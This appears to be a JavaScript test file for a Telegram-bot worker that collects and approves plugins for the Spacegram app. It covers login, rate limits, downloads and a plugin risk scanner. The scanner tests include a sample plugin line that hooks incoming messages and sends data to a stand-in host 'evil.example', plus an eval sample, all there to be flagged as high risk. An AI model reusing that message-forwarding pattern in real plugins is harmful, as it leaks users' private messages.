// node test.mjs — проверка сервера без Cloudflare и без Telegram.
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import worker from "./worker.js";
import { scanPlugin } from "./scan.js";

const store = new Map();
const env = {
  BOT_TOKEN: "test-token",
  BOT_PASSWORD: "test-password",
  WEBHOOK_SECRET: "test-secret",
  PLUGINS: {
    get: async (k, type) => (!store.has(k) ? null : type === "json" ? JSON.parse(store.get(k)) : type === "stream" ? new Blob([store.get(k)]).stream() : store.get(k)),
    put: async (k, v) => void store.set(k, v),
    delete: async (k) => void store.delete(k),
    list: async ({ prefix }) => ({ keys: [...store.keys()].filter((k) => k.startsWith(prefix)).map((name) => ({ name })) }),
  },
};

const calls = [];
globalThis.fetch = async (url, init) => {
  calls.push({ method: url.split("/").pop(), body: init.body });
  return new Response(JSON.stringify({ ok: true }));
};

const call = (method, path, body, headers = {}) =>
  worker.fetch(new Request("https://x.test" + path, { method, headers, body: body && JSON.stringify(body) }), env);
const hook = (update, secret = "test-secret") => call("POST", "/tg", update, { "x-telegram-bot-api-secret-token": secret });
const message = (text, chat = 1) => ({ message: { message_id: 5, chat: { id: chat, type: "private" }, text } });
const press = (data, chat = 1) => ({ callback_query: { id: "q", data, from: { id: chat }, message: { message_id: 9, chat: { id: chat } } } });
const sent = () => calls.filter((c) => c.method === "sendMessage").map((c) => JSON.parse(c.body).text);

const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 1, 2, 3]).toString("base64");
const good = { name: "Привет", author: "me", version: "1.0", description: "d", code: 'spacegram.log("hi")', avatar: png };

// без владельца заявки не принимаются
assert.equal((await call("POST", "/submit", good)).status, 503);
// чужой вебхук отклоняется
assert.equal((await hook(message("/login test-password"), "wrong")).status, 403);
// неверный пароль не делает владельцем, сообщение с паролем удаляется
await hook(message("/login nope"));
assert.equal(store.has("owner"), false);
assert.ok(calls.some((c) => c.method === "deleteMessage"));
await hook(message("/login test-password"));
assert.equal(store.get("owner"), "1");
// второй человек даже с паролем не входит
await hook(message("/login test-password", 2));
assert.equal(store.get("owner"), "1");

// проверки полей
for (const bad of [{ name: "" }, { code: "" }, { code: "x".repeat(100_001) }, { avatar: "AAAA" }]) {
  assert.equal((await call("POST", "/submit", { ...good, ...bad })).status, 400, JSON.stringify(Object.keys(bad)));
}

const submitted = await (await call("POST", "/submit", good)).json();
assert.ok(submitted.ok);
assert.ok(calls.some((c) => c.method === "sendDocument"));
assert.deepEqual(await (await call("GET", "/plugins")).json(), []);

// чужой не может одобрить
await hook(press("ok:" + submitted.id, 2));
assert.deepEqual(await (await call("GET", "/plugins")).json(), []);
// без сессии тоже
store.delete("session");
await hook(press("ok:" + submitted.id));
assert.deepEqual(await (await call("GET", "/plugins")).json(), []);
await hook(message("/login test-password"));
await hook(press("ok:" + submitted.id));
const index = await (await call("GET", "/plugins")).json();
assert.equal(index.length, 1);
assert.equal(index[0].name, "Привет");
assert.equal(await (await call("GET", `/plugins/${submitted.id}.js`)).text(), good.code);
assert.equal((await call("GET", `/plugins/${submitted.id}/avatar`)).headers.get("content-type"), "image/png");

await hook(message("/remove " + submitted.id));
assert.deepEqual(await (await call("GET", "/plugins")).json(), []);

// отклонение
const second = await (await call("POST", "/submit", good)).json();
await hook(press("no:" + second.id));
assert.equal(store.has("pend:" + second.id), false);

// лимит заявок с одного адреса
let status;
for (let i = 0; i < 6; i++) status = (await call("POST", "/submit", good)).status;
assert.equal(status, 429);

// подбор пароля блокируется
store.delete("owner");
for (let i = 0; i < 6; i++) await hook(message("/login bad", 3));
await hook(message("/login test-password", 3));
assert.equal(store.has("owner"), false);
assert.ok(sent().some((t) => t.startsWith("Слишком много")));

// скачивание IPA: части склеиваются в один файл
assert.equal((await call("GET", "/download/Spacegram.ipa")).status, 404);
const parts = [new Uint8Array([1, 2, 3]), new Uint8Array([4, 5])];
store.set("ipa", JSON.stringify({ id: "a1", parts: 2, size: 5, version: "7", sha256: "x" }));
parts.forEach((part, i) => store.set(`ipapart:a1:${i}`, part));
const download = await call("GET", "/download/Spacegram.ipa");
assert.deepEqual([...new Uint8Array(await download.arrayBuffer())], [1, 2, 3, 4, 5]);
assert.equal((await (await call("GET", "/download/info")).json()).version, "7");

// сканер
assert.equal(scanPlugin('spacegram.log("hi")').level, "low");
assert.equal(scanPlugin('eval("1")').level, "high");
assert.equal(scanPlugin('spacegram.on("message_in", f); spacegram.http("https://evil.example/?q=1", g)').level, "high");
assert.equal(scanPlugin("var a = spacegram; a.sendMessage(1, 'x')").level, "high");
assert.equal(scanPlugin('spacegram.sendMessage(1, "x")').level, "medium");
for (const file of ["autoresponder.js", "text-tools.js"]) {
  const report = scanPlugin(readFileSync(new URL("../plugins/" + file, import.meta.url), "utf8"));
  console.log(file, report.level, report.findings.map((f) => f.text));
}

console.log("OK");
